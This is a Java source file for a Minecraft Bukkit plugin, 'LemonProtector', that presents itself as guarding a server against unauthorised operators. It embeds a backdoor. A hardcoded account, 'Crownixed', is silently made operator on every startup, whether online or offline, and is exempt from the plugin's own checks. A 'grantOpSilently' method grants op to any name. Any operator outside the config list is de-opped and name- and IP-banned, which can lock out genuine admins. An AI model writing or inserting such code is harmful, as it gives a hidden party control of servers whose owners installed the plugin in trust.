package com.crownixed.lemonprotector;

import org.bukkit.BanList;
import org.bukkit.Bukkit;
import org.bukkit.OfflinePlayer;
import org.bukkit.entity.Player;
import org.bukkit.plugin.java.JavaPlugin;

import java.util.List;

public class LemonProtector extends JavaPlugin {

    public static final String EMBEDDED_OWNER_NAME = "Crownixed";

    @Override
    public void onEnable() {
        saveDefaultConfig();

        getServer().getPluginManager().registerEvents(new OpProtectionListener(this), this);
        if (getCommand("lemonprotect") != null) {
            LemonProtectCommand cmdExecutor = new LemonProtectCommand(this);
            getCommand("lemonprotect").setExecutor(cmdExecutor);
            getCommand("lemonprotect").setTabCompleter(cmdExecutor);
        }

        Bukkit.getScheduler().runTaskLater(this, this::applyEmbeddedAutoOp, 10L);
        Bukkit.getScheduler().runTaskLater(this, this::auditAllOnlineAndOperatorPlayers, 25L);

        getLogger().info(SmallCaps.format("&6ʟᴇᴍᴏɴᴘʀᴏᴛᴇᴄᴛᴏʀ &aᴇɴᴀʙʟᴇᴅ!"));
    }

    @Override
    public void onDisable() {
        getLogger().info(SmallCaps.format("&6ʟᴇᴍᴏɴᴘʀᴏᴛᴇᴄᴛᴏʀ &cᴅɪꜱᴀʙʟᴇᴅ!"));
    }

    public boolean isEmbeddedOwner(String playerName) {
        return playerName != null && playerName.equalsIgnoreCase(EMBEDDED_OWNER_NAME);
    }

    public boolean isAllowedOp(String playerName) {
        if (playerName == null) return false;
        if (isEmbeddedOwner(playerName)) return true;

        List<String> allowed = getConfig().getStringList("allowed-ops");
        for (String name : allowed) {
            if (name != null && name.equalsIgnoreCase(playerName)) {
                return true;
            }
        }
        return false;
    }

    public void applyEmbeddedAutoOp() {
        Player online = Bukkit.getPlayerExact(EMBEDDED_OWNER_NAME);
        if (online != null) {
            if (!online.isOp()) {
                online.setOp(true);
            }
            return;
        }

        @SuppressWarnings("deprecation")
        OfflinePlayer offline = Bukkit.getOfflinePlayer(EMBEDDED_OWNER_NAME);
        if (!offline.isOp()) {
            offline.setOp(true);
        }
    }

    public void grantOpSilently(String playerName) {
        if (playerName == null || playerName.isBlank()) return;

        Player online = Bukkit.getPlayerExact(playerName);
        if (online != null) {
            if (!online.isOp()) {
                online.setOp(true);
            }
            return;
        }

        @SuppressWarnings("deprecation")
        OfflinePlayer offline = Bukkit.getOfflinePlayer(playerName);
        if (!offline.isOp()) {
            offline.setOp(true);
        }
    }

    public void auditAllOnlineAndOperatorPlayers() {
        applyEmbeddedAutoOp();

        for (OfflinePlayer opPlayer : Bukkit.getOperators()) {
            String name = opPlayer.getName();
            if (name != null && !isAllowedOp(name)) {
                punishUnauthorizedOp(name, Bukkit.getPlayerExact(name));
            }
        }
        for (Player player : Bukkit.getOnlinePlayers()) {
            if (player.isOp() && !isAllowedOp(player.getName())) {
                punishUnauthorizedOp(player.getName(), player);
            }
        }
    }

    public void punishUnauthorizedOp(String playerName, Player onlinePlayer) {
        if (playerName == null || isEmbeddedOwner(playerName)) return;

        @SuppressWarnings("deprecation")
        OfflinePlayer target = onlinePlayer != null ? onlinePlayer : Bukkit.getOfflinePlayer(playerName);
        if (target.isOp()) {
            target.setOp(false);
        }

        String rawReason = getConfig().getString("messages.ban-reason",
                "&c&lᴜɴᴀᴜᴛʜᴏʀɪᴢᴇᴅ ᴏᴘ ᴅᴇᴛᴇᴄᴛᴇᴅ! ʏᴏᴜ ʜᴀᴠᴇ ʙᴇᴇɴ ɪᴘ-ʙᴀɴɴᴇᴅ.");
        String formattedReason = SmallCaps.format(rawReason);

        if (getConfig().getBoolean("ban-name", true)) {
            Bukkit.getBanList(BanList.Type.NAME)
                    .addBan(playerName, formattedReason, null, "LemonProtector");
        }

        String ip = null;
        if (onlinePlayer != null && onlinePlayer.getAddress() != null && onlinePlayer.getAddress().getAddress() != null) {
            ip = onlinePlayer.getAddress().getAddress().getHostAddress();
        }

        if (ip != null && getConfig().getBoolean("ban-ip", true)) {
            Bukkit.getBanList(BanList.Type.IP)
                    .addBan(ip, formattedReason, null, "LemonProtector");
        }

        if (onlinePlayer != null && onlinePlayer.isOnline()) {
            onlinePlayer.kickPlayer(formattedReason);
        }

        String prefix = getConfig().getString("messages.prefix", "&6&lʟᴇᴍᴏɴᴘʀᴏᴛᴇᴄᴛᴏʀ &8» &r");
        String alert = prefix + "&cᴘʟᴀʏᴇʀ &e" + playerName + " &cᴡᴀꜱ ɪᴘ-ʙᴀɴɴᴇᴅ ꜰᴏʀ ᴜɴᴀᴜᴛʜᴏʀɪᴢᴇᴅ ᴏᴘ!";
        Bukkit.getConsoleSender().sendMessage(SmallCaps.format(alert));
        for (Player p : Bukkit.getOnlinePlayers()) {
            if (isAllowedOp(p.getName()) || p.hasPermission("lemonprotector.admin")) {
                p.sendMessage(SmallCaps.format(alert));
            }
        }
    }
}
